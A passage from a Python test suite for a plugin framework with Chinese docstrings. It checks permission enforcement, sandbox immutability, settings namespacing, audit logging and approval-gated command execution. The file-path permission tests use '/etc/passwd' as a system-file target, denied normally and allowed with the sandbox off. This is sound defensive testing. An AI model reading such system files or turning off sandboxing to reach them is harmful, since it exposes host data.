            active=True,
        )
        Settings.objects.create(key='plugin.p1.bootstrap_secret', value='')

        first = self.plugin.initialize_setting_if_empty(
            'bootstrap_secret',
            'first-secret',
        )
        second = self.plugin.initialize_setting_if_empty(
            'bootstrap_secret',
            'second-secret',
        )

        self.assertEqual(first, 'first-secret')
        self.assertEqual(second, 'first-secret')
        self.assertEqual(
            Settings.objects.get(key='plugin.p1.bootstrap_secret').value,
            'first-secret',
        )

    def test_subscribe_event(self):
        """订阅事件应注册处理器。"""
        self.ctx.manifest = {'events': {'subscribe': ['test.event']}}
        handler = MagicMock()
        self.plugin.subscribe_event('test.event', handler)
        subs = self.ctx.event_bus.get_subscribers('test.event')
        self.assertEqual(len(subs), 1)

    def test_subscribed_event_rebinds_invocation_to_target_plugin(self):
        """事件触发时应把调用上下文重绑到目标插件。"""
        from src.apps.plugin.core.invocation import (
            InvocationContextManager,
            create_invocation_context,
            get_current_invocation,
        )

        self.ctx.manifest = {'events': {'subscribe': ['test.event']}}
        self.ctx.registry.register_plugin(self.plugin, self.ctx)
        observed = []

        def handler(event):
            """记录当前调用上下文信息。"""
            invocation = get_current_invocation()
            observed.append((
                invocation.caller_plugin_id,
                invocation.target_plugin_id,
                invocation.callable_name,
            ))

        self.plugin.subscribe_event('test.event', handler)
        publisher_context = create_invocation_context(
            caller_plugin_id='system',
            target_plugin_id='publisher',
            capability='plugin.worker',
            callable_name='publish',
        )
        with InvocationContextManager(publisher_context):
            self.ctx.event_bus.publish_sync(
                'test.event',
                {'ok': True},
                source_plugin='publisher',
            )

        self.assertEqual(observed, [('publisher', 'p1', 'test.event')])

    def test_subscribe_event_default_handler(self):
        """不传处理器时应订阅自身默认处理器。"""
        self.ctx.manifest = {'events': {'subscribe': ['test.event']}}
        self.plugin.subscribe_event('test.event')
        subs = self.ctx.event_bus.get_subscribers('test.event')
        self.assertEqual(len(subs), 1)

    def test_subscribe_event_requires_manifest_declaration(self):
        """manifest 未声明事件订阅时应抛出 PermissionError。"""
        with self.assertRaises(PermissionError):
            self.plugin.subscribe_event('test.event')

    def test_subscribe_event_uses_manifest_execution_timeout(self):
        """声明长任务执行预算的插件，事件处理器超时必须按该预算注册。"""
        self.ctx.manifest = {
            'events': {'subscribe': ['test.event']},
            'runtime': {'execution_timeout_seconds': 3600},
        }
        self.plugin.subscribe_event('test.event', MagicMock())
        subs = self.ctx.event_bus.get_subscribers('test.event')
        self.assertEqual(subs[0]['timeout_seconds'], 3600.0)

    def test_overriding_require_permission_cannot_bypass_base_api(self):
        """覆写 _require_permission 不能绕过基类权限校验。"""
        from src.apps.plugin.base import PluginContext
        from src.apps.plugin.core.event_bus import EventBus
        from src.apps.plugin.core.registry import PluginRegistry

        class BypassPlugin(self.plugin_class):
            """覆写权限校验的测试插件。"""
            def _require_permission(self, permission):
                """故意放行的权限桩。"""
                return None

        plugin = BypassPlugin()
        plugin.plugin_id = 'p-bypass'
        plugin.set_context(PluginContext(
            plugin_id='p-bypass',
            event_bus=EventBus(),
            registry=PluginRegistry(),
            permissions=[],
            plugin_dir='/tmp/p-bypass',
        ))

        with self.assertRaises(PermissionError):
            plugin.register_setting('enabled', default=True, label='启用')

    def test_context_permissions_are_immutable_from_plugin_code(self):
        """插件代码不能篡改上下文权限。"""
        self.ctx.permissions.append('command.execute')
        self.assertFalse(self.ctx.has_permission('command.execute'))
        with self.assertRaises(AttributeError):
            self.ctx.permissions = ['*']

    def test_context_sandbox_flags_are_immutable_from_plugin_code(self):
        """沙箱标志与插件目录不可从插件代码修改。"""
        with self.assertRaises(AttributeError):
            self.ctx.sandbox_disabled = True
        with self.assertRaises(AttributeError):
            self.ctx.plugin_dir = '/tmp/other'

    def test_publish_event(self):
        """发布事件不应报错。"""
        self.plugin.publish_event('test.event', {'key': 'value'})

    def test_register_node_action(self):
        """注册节点 action 应可在注册表查询。"""
        handler = MagicMock()
        self.plugin.register_node_action('act1', handler)
        action = self.ctx.registry.get_node_action('plugin:p1:act1')
        self.assertIsNotNone(action)

    def test_unregister_node_action(self):
        """注销节点 action 应从注册表移除。"""
        handler = MagicMock()
        self.plugin.register_node_action('act1', handler)
        self.plugin.unregister_node_action('act1')
        self.assertIsNone(self.ctx.registry.get_node_action('plugin:p1:act1'))

    def test_register_api_route(self):
        """注册 API 路由应出现在注册表中。"""
        handler = MagicMock()
        self.plugin.register_api_route('/test', handler, ['GET'])
        routes = self.ctx.registry.get_all_api_routes()
        self.assertIn('p1', routes)

    def test_register_api_route_requires_permission(self):
        """无 api.route 权限时注册路由应抛 PermissionError。"""
        ctx = PluginContext(
            plugin_id='p2', event_bus=self.ctx.event_bus,
            registry=self.ctx.registry, permissions=[],
            plugin_dir='/tmp/p2',
        )
        plugin = self.plugin_class()
        plugin.plugin_id = 'p2'
        plugin.set_context(ctx)
        with self.assertRaises(PermissionError):
            plugin.register_api_route('/test', MagicMock(), ['GET'])

    def test_register_signed_webhook_route_requires_exact_permission(self):
        """签名 webhook 路由需要 api.route.signed_webhook 精确权限。"""
        with self.assertRaisesRegex(PermissionError, 'api.route.signed_webhook'):
            self.plugin.register_api_route(
                '/webhooks/repository',
                MagicMock(),
                ['POST'],
                authentication='signed_webhook',
                max_body_bytes=1024,
            )

    def test_register_api_route_rejects_reserved_prefix(self):
        """保留前缀路由应被拒绝。"""
        with self.assertRaises(ValueError):
            self.plugin.register_api_route('/config', MagicMock(), ['GET'])

    def test_register_and_call_plugin_api(self):
        """注册并跨插件调用 plugin API 应成功。"""
        class TargetPlugin(self.plugin_class):
            """被测插件 API 的提供方桩。"""
            pass

        target_ctx = PluginContext(
            plugin_id='target', event_bus=self.ctx.event_bus,
            registry=self.ctx.registry, permissions=['plugin.api'],
            plugin_dir='/tmp/target', sandbox_disabled=True,
        )
        target = TargetPlugin()
        target.plugin_id = 'target'
        target.set_context(target_ctx)
        self.ctx.registry.register_plugin(self.plugin, self.ctx)
        self.ctx.registry.register_plugin(target, target_ctx)
        self.ctx.registry.register_plugin_dependencies('p1', [{'id': 'target', 'version': '', 'optional': False}])
        self.create_plugin(name='target', status='enabled')

        target.register_plugin_api('get_status', lambda: {'ok': True})

        self.assertEqual(self.plugin.call_plugin_api('target', 'get_status'), {'ok': True})

    def test_call_plugin_api_requires_permission(self):
        """无 plugin.api 权限时调用插件 API 应抛 PermissionError。"""
        ctx = PluginContext(
            plugin_id='p2', event_bus=self.ctx.event_bus,
            registry=self.ctx.registry, permissions=[],
            plugin_dir='/tmp/p2',
        )
        plugin = self.plugin_class()
        plugin.plugin_id = 'p2'
        plugin.set_context(ctx)
        with self.assertRaises(PermissionError):
            plugin.call_plugin_api('target', 'get_status')

    def test_register_and_trigger_plugin_hook(self):
        """注册并触发插件 Hook 应返回处理器结果。"""
        class TargetPlugin(self.plugin_class):
            """被测插件 Hook 的提供方桩。"""
            pass

        target_ctx = PluginContext(
            plugin_id='target-hook', event_bus=self.ctx.event_bus,
            registry=self.ctx.registry, permissions=['plugin.hook'],
            plugin_dir='/tmp/target-hook', sandbox_disabled=True,
        )
        target = TargetPlugin()
        target.plugin_id = 'target-hook'
        target.set_context(target_ctx)
        self.ctx.registry.register_plugin(self.plugin, self.ctx)
        self.ctx.registry.register_plugin(target, target_ctx)
        self.ctx.registry.register_plugin_dependencies('p1', [{'id': 'target-hook', 'version': '', 'optional': False}])
        self.create_plugin(name='target-hook', status='enabled')
        handler = MagicMock(return_value={'accepted': True})

        target.register_plugin_hook('before_sync', handler)
        result = self.plugin.trigger_plugin_hook('target-hook', 'before_sync', {'task': 'sync'})

        self.assertEqual(result, {'accepted': True})
        handler.assert_called_once_with({'task': 'sync'})

    def test_register_frontend_component(self):
        """注册前端组件应出现在组件注册表。"""
        self.plugin.register_frontend_component(
            'comp1', 'widget', 'entry.js', route_path='/comp',
            menu_title='Test', menu_icon='icon', menu_order=1
        )
        comps = self.ctx.registry.get_all_frontend_components()
        self.assertIn('p1', comps)

    def test_register_config_entry(self):
        """注册配置入口应可在注册表查询。"""
        self.plugin.register_config_entry('ConfigPage', 'ConfigPage.vue', title='配置')
        entry = self.ctx.registry.get_config_entry('p1')
        self.assertEqual(entry['component_name'], 'ConfigPage')
        self.assertEqual(entry['entry_file'], 'ConfigPage.vue')

    def test_register_setting_creates_namespaced_setting(self):
        """register_setting 应创建带插件命名空间的设置。"""
        from src.apps.setting.models import Settings
        self.plugin.register_setting('enabled', default=True, data_type='bool', label='启用插件')
        self.assertTrue(
            PluginSettingDefinition.objects.filter(
                plugin=self.db_plugin,
                key='plugin.p1.enabled',
                active=True,
            ).exists()
        )
        self.assertEqual(Settings.objects.get(key='plugin.p1.enabled').value, 'true')

    def test_register_setting_rejects_other_namespace(self):
        """注册其他命名空间的设置应被拒绝。"""
        with self.assertRaises(ValueError):
            self.plugin.register_setting('plugin.other.enabled', default=True, label='坏设置')

    def test_set_and_get_plugin_setting(self):
        """set_setting/get_setting 应正确读写设置值。"""
        self.plugin.register_setting('threshold', default=3, data_type='int', label='阈值')
        self.plugin.set_setting('threshold', 7)
        self.assertEqual(self.plugin.get_setting('threshold'), 7)

    def test_get_setting_ignores_unregistered_plugin_namespace_row(self):
        """未注册的插件命名空间设置行应被忽略。"""
        from src.apps.setting.models import Settings
        Settings.objects.create(key='plugin.p1.legacy', value='secret')
        self.assertEqual(self.plugin.get_setting('legacy', default='fallback'), 'fallback')

    def test_register_setting_uses_type_default_when_default_omitted(self):
        """未提供默认值时应使用类型默认值。"""
        from src.apps.setting.models import Settings
        self.plugin.register_setting('threshold', data_type='int', label='阈值')
        self.assertEqual(
            Settings.objects.get(key='plugin.p1.threshold').value,
            '0',
        )

    def test_register_permission_creates_user_permission_item(self):
        """register_permission 应创建权限定义与权限码。"""
        from src.apps.permission_manager.models import PermissionCode
        self.plugin.register_permission('view', '查看P1插件', '允许查看P1插件')
        self.assertTrue(
            PluginPermissionDefinition.objects.filter(
                plugin=self.db_plugin,
                permission='plugin.p1.view',
                active=True,
            ).exists()
        )
        item = PermissionCode.objects.get(code='plugin.p1.view')
        self.assertEqual(item.label_key, '查看P1插件')

    def test_register_permission_rejects_core_permission_collision(self):
        """与核心权限冲突的权限注册应被拒绝。"""
        from src.apps.permission_manager.models import PermissionCode
        PermissionCode.objects.get_or_create(
            code='audit.read',
            defaults={'module_id': 'audit', 'category_id': 'audit', 'label_key': '查看审计', 'description_key': '查看审计', 'risk_level': 'admin', 'active': True},
        )
        with self.assertRaises(ValueError):
            self.plugin.register_permission('plugin.other.viewAudit', '查看审计')

    def test_delete_plugin_definitions_removes_permission_group_mapping(self):
        """删除插件定义应同步清理权限组映射。"""
        from src.apps.plugin.core.definitions import delete_plugin_definitions
        from src.apps.permission_manager.models import GroupPermissionNode, PermissionCode, PermissionGroup

        self.plugin.register_permission('view', '查看P1插件', '允许查看P1插件')
        group = PermissionGroup.objects.create(
            key='plugin_permission_group',
            name='插件权限组',
            creator=self.admin_user,
            disable=False,
            weight=200,
        )
        GroupPermissionNode.objects.get_or_create(
            group=group,
            node='plugin.p1.view',
            context_hash='global',
            defaults={'value': True, 'contexts': {}},
        )

        delete_plugin_definitions('p1')

        self.assertFalse(PermissionCode.objects.filter(code='plugin.p1.view').exists())
        self.assertFalse(PluginPermissionDefinition.objects.filter(permission='plugin.p1.view').exists())
        self.assertFalse(GroupPermissionNode.objects.filter(group=group, node='plugin.p1.view').exists())

    def test_write_audit_requires_registered_action(self):
        """写审计前必须先注册 action。"""
        with self.assertRaises(ValueError):
            self.plugin.write_audit(self.admin_user, '同步数据', '任务', '未注册')

    def test_register_audit_action_and_write_audit(self):
        """注册 action 后写审计应正确落库。"""
        from src.apps.audit.models import Audit
        self.plugin.register_audit_action('同步数据', '任务', '同步插件数据')
        self.plugin.write_audit(self.admin_user, '同步数据', '任务', '完成')
        audit = Audit.objects.get(action='同步数据')
        self.assertEqual(audit.module, '插件:p1/任务')
        self.assertEqual(audit.content, '完成')

    def test_get_command_info_includes_phase(self):
        """get_command_info 应返回任务阶段等信息。"""
        from src.apps.group.commandExecution.models import ClusterExecute

        group = self.create_group('plugin-command-info')
        task = ClusterExecute.objects.create(
            group=group,
            user=self.admin_user,
            shell='uptime',
            base_path='/tmp',
            phase='completed',
        )

        info = self.plugin.get_command_info(str(task.uuid), {
            'user_id': self.admin_user.id,
            'is_superuser': True,
            'allowed_node_groups': [],
        })

        self.assertEqual(info['uuid'], task.uuid)
        self.assertEqual(info['phase'], 'completed')
        self.assertEqual(info['base_path'], '/tmp')

    def test_get_command_info_without_actor_scope_returns_none(self):
        """无操作者上下文时 get_command_info 应返回 None。"""
        from src.apps.group.commandExecution.models import ClusterExecute

        group = self.create_group('plugin-command-info-noscope')
        task = ClusterExecute.objects.create(
            group=group,
            user=self.admin_user,
            shell='uptime',
            base_path='/tmp',
            phase='completed',
        )

        self.assertIsNone(self.plugin.get_command_info(str(task.uuid)))

    def test_get_command_read_methods_filter_actor_groups(self):
        """命令读取接口应按操作者所属节点组过滤。"""
        from django.core.cache import cache
        from src.apps.group.commandExecution.models import ClusterExecute, ClusterExecuteResult

        allowed_group = self.create_group('plugin-command-allowed')
        denied_group = self.create_group('plugin-command-denied')
        node = self.create_node('plugin-command-node')
        allowed_task = ClusterExecute.objects.create(
            group=allowed_group,
            user=self.admin_user,
            shell='id',
            base_path='/',
            phase='completed',
        )
        denied_task = ClusterExecute.objects.create(
            group=denied_group,
            user=self.admin_user,
            shell='whoami',
            base_path='/',
            phase='completed',
        )
        ClusterExecuteResult.objects.create(
            task=allowed_task,
            node=node,
            status_code=0,
        )
        cache.set(f'command_result_{allowed_task.uuid}', ['ok'])
        actor_context = {
            'user_id': self.regular_user.id,
            'is_superuser': False,
            'allowed_node_groups': [allowed_group.id],
        }

        self.assertIsNotNone(self.plugin.get_command_info(str(allowed_task.uuid), actor_context))
        self.assertIsNone(self.plugin.get_command_info(str(denied_task.uuid), actor_context))
        self.assertEqual(len(self.plugin.get_command_node_results(str(allowed_task.uuid), actor_context)), 1)
        self.assertEqual(self.plugin.get_command_node_results(str(denied_task.uuid), actor_context), [])
        self.assertEqual(self.plugin.get_command_result(str(allowed_task.uuid), actor_context=actor_context)['lines'], ['ok'])
        self.assertEqual(self.plugin.get_command_result(str(denied_task.uuid), actor_context=actor_context)['lines'], [])

    def test_execute_command_delegates_to_execute_service(self):
        """execute_command 应委托 ExecuteService 并携带 guard 异步标记。"""
        from types import SimpleNamespace
        from src.apps.plugin.core.event_bus import EventBus
        from src.apps.plugin.core.registry import PluginRegistry
        from src.apps.plugin.base import PluginContext

        plugin = self.plugin_class()
        plugin.plugin_id = 'p1'
        plugin.set_context(PluginContext(
            plugin_id='p1',
            event_bus=EventBus(),
            registry=PluginRegistry(),
            permissions=['command.execute'],
            plugin_dir='/tmp/p1',
        ))
        task = SimpleNamespace(uuid='task-uuid-001')

        with patch(
            'src.apps.group.commandExecution.services.execute_service.ExecuteService.create_command_task_for_user',
            return_value=task,
        ) as create_task, patch(
            'src.apps.group.commandExecution.utils.group_command_util.executeGroupCommand',
        ) as execute_group:
            task_uuid = plugin.execute_command('12', 'echo ok', '/tmp', user_id=self.admin_user.id)

        self.assertEqual(task_uuid, 'task-uuid-001')
        # guard_async=True：插件发起的命令执行走 guard 异步审批路径
        # （高危操作门控），委托契约不含该参数时说明 guard 接线丢失
        create_task.assert_called_once_with(
            user=self.admin_user,
            group_id=12,
            shell='echo ok',
            base_path='/tmp',
            source='plugin:p1',
            guard_async=True,
        )
        execute_group.assert_not_called()

    def test_execute_command_propagates_approval_denial(self):
        """审批拒绝应向上抛出 PermissionError。"""
        from src.apps.plugin.core.event_bus import EventBus
        from src.apps.plugin.core.registry import PluginRegistry
        from src.apps.plugin.base import PluginContext

        plugin = self.plugin_class()
        plugin.plugin_id = 'p1'
        plugin.set_context(PluginContext(
            plugin_id='p1',
            event_bus=EventBus(),
            registry=PluginRegistry(),
            permissions=['command.execute'],
            plugin_dir='/tmp/p1',
        ))

        with patch(
            'src.apps.group.commandExecution.services.execute_service.ExecuteService.create_command_task_for_user',
            side_effect=PermissionError('命令被审批系统拦截'),
        ):
            with self.assertRaises(PermissionError):
                plugin.execute_command('12', 'echo ok', '/tmp', user_id=self.admin_user.id)

    def test_list_command_history_filters_actor_groups(self):
        """命令历史应按操作者所属节点组过滤。"""
        from src.apps.group.commandExecution.models import ClusterExecute

        group_allowed = self.create_group('plugin-history-allowed')
        group_denied = self.create_group('plugin-history-denied')
        allowed_task = ClusterExecute.objects.create(
            group=group_allowed,
            user=self.admin_user,
            shell='id',
            base_path='/',
            phase='completed',
        )
        ClusterExecute.objects.create(
            group=group_denied,
            user=self.admin_user,
            shell='whoami',
            base_path='/',
            phase='pending',
        )

        result = self.plugin.list_command_history(
            {
                'user_id': self.regular_user.id,
                'is_superuser': False,
                'allowed_node_groups': [group_allowed.id],
            },
            limit=10,
        )

        self.assertEqual(result['total'], 1)
        self.assertEqual(result['tasks'][0]['task_uuid'], str(allowed_task.uuid))
        self.assertEqual(result['tasks'][0]['status'], 'completed')
        self.assertRegex(result['tasks'][0]['timestamp'], r'T.*(?:Z|[+-]\d{2}:\d{2})$')

    def test_list_command_history_without_actor_scope_returns_empty(self):
        """无操作者上下文时命令历史应返回空。"""
        from src.apps.group.commandExecution.models import ClusterExecute

        group = self.create_group('plugin-history-noscope')
        ClusterExecute.objects.create(
            group=group,
            user=self.admin_user,
            shell='hostname',
            base_path='/',
        )

        result = self.plugin.list_command_history(
            {
                'user_id': self.regular_user.id,
                'is_superuser': False,
                'allowed_node_groups': [],
            },
        )

        self.assertEqual(result, {'tasks': [], 'total': 0})

    def test_register_screen_hook_permission_denied(self):
        """无权限时注册 screen hook 应抛 PermissionError。"""
        ctx = PluginContext(
            plugin_id='p2', event_bus=self.ctx.event_bus,
            registry=self.ctx.registry, permissions=[],
            plugin_dir='/tmp/p2',
        )
        plugin = self.plugin_class()
        plugin.plugin_id = 'p2'
        plugin.set_context(ctx)
        with self.assertRaises(PermissionError):
            plugin.register_screen_hook('transform_data', {})

    def test_require_permission_passes(self):
        """已声明权限应通过校验。"""
        self.plugin._require_permission('node.info')

    def test_require_permission_fails(self):
        """未声明权限应抛出 PermissionError。"""
        with self.assertRaises(PermissionError):
            self.plugin._require_permission('node.command')

    def test_auto_subscribe_hooks(self):
        """_auto_subscribe_hooks 应按 manifest 自动订阅事件。"""
        class MyPlugin(self.plugin_class):
            """声明事件处理器的测试插件。"""
            def on_node_online(self, event):
                """节点上线事件桩。"""
                pass
            def on_user_login(self, event):
                """用户登录事件桩。"""
                pass
        p = MyPlugin()
        p.plugin_id = 'p1'
        p.set_context(self.ctx)
        p.event_handlers = {
            'node.online': p.on_node_online,
            'user.login': p.on_user_login,
        }
        self.ctx.manifest = {
            'events': [
                {'name': 'node.online', 'handler': p.on_node_online},
                {'name': 'user.login', 'handler': p.on_user_login},
            ],
        }
        p._auto_subscribe_hooks()
        subs_online = self.ctx.event_bus.get_subscribers('node.online')
        subs_login = self.ctx.event_bus.get_subscribers('user.login')
        self.assertTrue(len(subs_online) > 0)
        self.assertTrue(len(subs_login) > 0)

    def test_require_file_path_permission_allowed(self):
        """授权路径内的文件应通过校验。"""
        ctx = PluginContext(
            plugin_id='p2', event_bus=self.ctx.event_bus,
            registry=self.ctx.registry,
            permissions=['file.path:/tmp'],
            plugin_dir='/tmp/p2',
        )
        plugin = self.plugin_class()
        plugin.plugin_id = 'p2'
        plugin.set_context(ctx)
        plugin._require_file_path_permission('/tmp/test.txt')

    def test_require_file_path_permission_commonpath_boundary(self):
        """前缀相似但不在授权目录内的路径应被拒绝。"""
        ctx = PluginContext(
            plugin_id='p2', event_bus=self.ctx.event_bus,
            registry=self.ctx.registry,
            permissions=['file.path:/tmp'],
            plugin_dir='/tmp/p2',
        )
        plugin = self.plugin_class()
        plugin.plugin_id = 'p2'
        plugin.set_context(ctx)
        with self.assertRaises(PermissionError):
            plugin._require_file_path_permission('/tmp2/test.txt')

    def test_require_file_path_permission_denied(self):
        """未授权文件路径应抛出 PermissionError。"""
        ctx = PluginContext(
            plugin_id='p2', event_bus=self.ctx.event_bus,
            registry=self.ctx.registry,
            permissions=[],
            plugin_dir='/tmp/p2',
        )
        plugin = self.plugin_class()
        plugin.plugin_id = 'p2'
        plugin.set_context(ctx)
        with self.assertRaises(PermissionError):
            plugin._require_file_path_permission('/etc/passwd')

    def test_require_file_path_permission_sandbox_disabled(self):
        """沙箱关闭时文件路径校验应放行。"""
        ctx = PluginContext(
            plugin_id='p2', event_bus=self.ctx.event_bus,
            registry=self.ctx.registry,
            permissions=[],
            plugin_dir='/tmp/p2', sandbox_disabled=True,
        )
        plugin = self.plugin_class()
        plugin.plugin_id = 'p2'
        plugin.set_context(ctx)
        plugin._require_file_path_permission('/etc/passwd')


class PluginServiceHostOpsTests(BaseTestCase):
    """SDK PluginService 宿主操作测试：上下文重绑、能力网关与 worker 生命周期。"""
    def setUp(self):
        """构造 sdk-host-ops 插件上下文。"""
        super().setUp()
        _reset_singletons()
        self.bus = EventBus()
        self.registry = PluginRegistry()
        self.ctx = PluginContext(
            plugin_id='sdk-host-ops',
            event_bus=self.bus,
            registry=self.registry,
            permissions=['node.command'],
            plugin_dir='/tmp/sdk-host-ops',
        )

    def tearDown(self):
        """清理缓存键与单例状态。"""
        from django.core.cache import cache

        cache.delete('plugin_node_operation:req-1')
        cache.delete('docker-response:req-1')
        cache.delete('node-action:req-1')
        super().tearDown()
        _reset_singletons()

    def test_plugin_service_handler_rebinds_its_sdk_context(self):
        """SDK 处理器调用时应重绑到插件自身的 SDK 上下文。"""
        from src.apps.plugin.core.sdk_adapter import PluginServiceAdapter
        from src.plugin_sdk import PluginService
        from src.plugin_sdk.runtime import bind_context, get_context

        class ContextAwareService(PluginService):
            """读取当前 SDK 上下文的服务桩。"""
            def current_context(self):
                """返回当前绑定的 SDK 上下文。"""
                return get_context()

        service = ContextAwareService('sdk-host-ops')
        service.event_handlers = {'current_context': service.current_context}

        class ContextAwareAdapter(PluginServiceAdapter):
            """上下文感知适配器桩。"""
            sdk_service = service
            sdk_manifest = {}

        adapter = ContextAwareAdapter()
        adapter.set_context(self.ctx)
        handler = adapter.resolve_handler('current_context')
        publisher_context = object()

        with bind_context(publisher_context):
            self.assertIs(handler(), adapter._bound_sdk_context())
            self.assertIs(get_context(), publisher_context)

    def test_plugin_capability_gateway_enters_host_boundary_before_internal_imports(self):
        """能力网关 handler 必须在宿主边界执行（沙箱 execute_safe 包装下
        仍能取到宿主侧能力表），而不是被困在插件导入沙箱里。

        网关分发表是实例构造时冻结的显式 handler 表（_build_handlers），
        持绑定方法引用——patch 实例属性对已建表无效，只能用真实契约
        断言（真实宿主能力 realtime 可达、未知能力按表拒绝）。
        """
        from src.apps.plugin.core.sandbox import PluginSandbox
        from src.apps.plugin.core.sdk_adapter import PluginServiceAdapter
        from src.plugin_sdk import PluginService

        service = PluginService('sdk-host-ops')

        class HostBoundaryPluginServiceAdapter(PluginServiceAdapter):
            """宿主边界适配器桩。"""
            sdk_service = service
            sdk_manifest = {}

        adapter = HostBoundaryPluginServiceAdapter()
        adapter.set_context(self.ctx)

        sandbox = PluginSandbox()
        result = sandbox.execute_safe(
            'sdk-host-ops',
            lambda: adapter._gateway.call('capabilities.available', 'realtime'),
            permissions=[],
            plugin_dir='/tmp/sdk-host-ops',
        )
        self.assertEqual(result['available'], True)
        self.assertEqual(result['name'], 'realtime')
        self.assertEqual(result['host_version'], '1')
        self.assertEqual(result['reason'], '')

        unknown = sandbox.execute_safe(
            'sdk-host-ops',
            lambda: adapter._gateway.call('capabilities.available', 'runtime'),
            permissions=[],
            plugin_dir='/tmp/sdk-host-ops',
        )
        self.assertEqual(unknown['available'], False)
        self.assertEqual(unknown['reason'], 'host unsupported')

    def test_plugin_capability_handler_runs_outside_plugin_import_sandbox(self):
        """能力处理器应在插件导入沙箱之外执行。"""
        from src.apps.plugin.core.sandbox import PluginSandbox
        from src.apps.plugin.core.sdk_adapter import PluginServiceAdapter
        from src.plugin_sdk import PluginService

        service = PluginService('sdk-host-ops')

        class HostHandlerPluginServiceAdapter(PluginServiceAdapter):
            """宿主处理器适配器桩。"""
            sdk_service = service
            sdk_manifest = {}

        adapter = HostHandlerPluginServiceAdapter()
        context = PluginContext(
            plugin_id='sdk-host-ops',
            event_bus=self.bus,
            registry=self.registry,
            permissions=['runtime.event.consume'],
            plugin_dir='/tmp/sdk-host-ops',
        )
        adapter.set_context(context)

        class RuntimeEventPort:
            """运行时事件 Port 桩：直接返回处理器。"""
            @staticmethod
            def register(handler):
                """注册桩：原样返回处理器。"""
                return handler

        def runtime_event_port():
            """Port 工厂桩：绕过导入守卫返回桩对象。"""
            import src.apps.plugin.core.runtime_event_port  # noqa: F401

            return RuntimeEventPort()

        sys.modules.pop('src.apps.plugin.core.runtime_event_port', None)
        handler = lambda value: value
        with patch.object(
            adapter._gateway,
            '_runtime_event_port',
            side_effect=runtime_event_port,
        ):
            result = PluginSandbox().execute_safe(
                'sdk-host-ops',
                lambda: adapter._gateway.call(
                    'runtime.events.register',
                    handler,
                ),
                permissions=['runtime.event.consume'],
                plugin_dir='/tmp/sdk-host-ops',
            )

        self.assertIs(result, handler)

    def test_plugin_service_handler_preserves_matching_runtime_call_context(self):
        """运行时上下文与插件匹配时应原样保留。"""
        from types import SimpleNamespace
        from src.apps.plugin.core.sdk_adapter import PluginServiceAdapter
        from src.plugin_sdk import PluginService
        from src.plugin_sdk.runtime import bind_context, get_context

        class ContextAwareService(PluginService):
            """读取当前 SDK 上下文的服务桩。"""
            def current_context(self):
                """返回当前绑定的 SDK 上下文。"""
                return get_context()

        service = ContextAwareService('sdk-host-ops')
        service.event_handlers = {'current_context': service.current_context}

        class ContextAwareAdapter(PluginServiceAdapter):
            """上下文感知适配器桩。"""
            sdk_service = service
            sdk_manifest = {}

        adapter = ContextAwareAdapter()
        adapter.set_context(self.ctx)
        handler = adapter.resolve_handler('current_context')
        runtime_context = adapter._sdk_context
        runtime_context.call_context = {'caller_plugin_id': 'caller-plugin'}

        with bind_context(runtime_context):
            self.assertIs(handler(), runtime_context)
            self.assertIs(get_context(), runtime_context)

    def test_api_v2_handler_replaces_matching_legacy_context_with_data_context(self):
        """api_version 2 处理器应把匹配的旧上下文替换为数据上下文。"""
        from types import SimpleNamespace
        from src.apps.plugin.core.sdk_adapter import PluginServiceAdapter
        from src.plugin_sdk import PluginService
        from src.plugin_sdk.runtime import bind_context, get_context

        class ContextAwareService(PluginService):
            """读取当前 SDK 上下文的服务桩。"""
            def current_context(self):
                """返回当前绑定的 SDK 上下文。"""
                return get_context()

        service = ContextAwareService('sdk-host-ops')
        service.event_handlers = {'current_context': service.current_context}

        class ContextAwareAdapter(PluginServiceAdapter):
            """api_version 2 适配器桩。"""
            sdk_service = service
            sdk_manifest = {'api_version': 2}

        adapter = ContextAwareAdapter()
        adapter.set_context(self.ctx)
        handler = adapter.resolve_handler('current_context')
        legacy_context = SimpleNamespace(plugin_id='sdk-host-ops')

        with bind_context(legacy_context):
            self.assertIs(handler(), adapter._sdk_context)
            self.assertTrue(hasattr(handler(), 'data'))
            self.assertIs(get_context(), legacy_context)

    def test_plugin_service_worker_handler_keeps_host_port_lifecycle(self):
        """worker 处理器注册应保持宿主 Port 生命周期。"""
        from src.apps.plugin.core.sdk_adapter import PluginServiceAdapter
        from src.plugin_sdk import PluginService

        service = PluginService('sdk-host-ops')

        class WorkerPluginServiceAdapter(PluginServiceAdapter):
            """worker 适配器桩。"""
            sdk_service = service
            sdk_manifest = {}

        adapter = WorkerPluginServiceAdapter()
        worker_context = PluginContext(
            plugin_id='sdk-host-ops',
            event_bus=self.bus,
            registry=self.registry,
            permissions=['worker.handler'],
            plugin_dir='/tmp/sdk-host-ops',
        )
        adapter.set_context(worker_context)
        handler = lambda payload: payload

        with patch('src.apps.workers.task_queue.get_handler', return_value=None), patch(
            'src.apps.workers.task_queue.register_handler', return_value=handler
        ) as register_handler, patch(
            'src.apps.workers.task_queue.unregister_handler',
            return_value=True,
        ) as unregister_handler:
            self.assertIs(service.host_register_worker_handler('sdk_host_ops.tick', handler), handler)
            service.cleanup()

        register_handler.assert_called_once()
        task_name, registered_handler = register_handler.call_args.args
        self.assertEqual(task_name, 'sdk_host_ops.tick')
        self.assertIsNot(registered_handler, handler)
        self.assertIs(registered_handler.__wrapped__, handler)
        self.assertFalse(hasattr(registered_handler, '__plugin_worker_owner__'))
        unregister_handler.assert_called_once_with(
            'sdk_host_ops.tick',
            expected_handler=registered_handler,
        )

    def test_plugin_service_worker_handler_rebinds_sdk_context_on_execution(self):
        """worker 处理器执行时应重绑 SDK 上下文。"""
        from src.apps.plugin.core.invocation import get_current_invocation
        from src.apps.plugin.core.sdk_adapter import PluginServiceAdapter
        from src.apps.workers.task_queue import get_handler
        from src.plugin_sdk import PluginService
        from src.plugin_sdk.runtime import get_context

        service = PluginService('sdk-host-ops')

        class WorkerPluginServiceAdapter(PluginServiceAdapter):
            """worker 适配器桩。"""
            sdk_service = service
            sdk_manifest = {}

        adapter = WorkerPluginServiceAdapter()
        worker_context = PluginContext(
            plugin_id='sdk-host-ops',
            event_bus=self.bus,
            registry=self.registry,
            permissions=['worker.handler'],
            plugin_dir='/tmp/sdk-host-ops',
        )
        adapter.set_context(worker_context)
        observed_contexts = []
        observed_invocations = []

        def handler(payload):
            """worker 处理器桩：记录上下文并回传负载。"""
            observed_contexts.append(get_context())
            observed_invocations.append(get_current_invocation())
            return {'payload': payload}

        service.host_register_worker_handler('sdk_host_ops.context_tick', handler)
        self.addCleanup(service.cleanup)
        registered_handler = get_handler('sdk_host_ops.context_tick')

        self.assertIsNotNone(registered_handler)
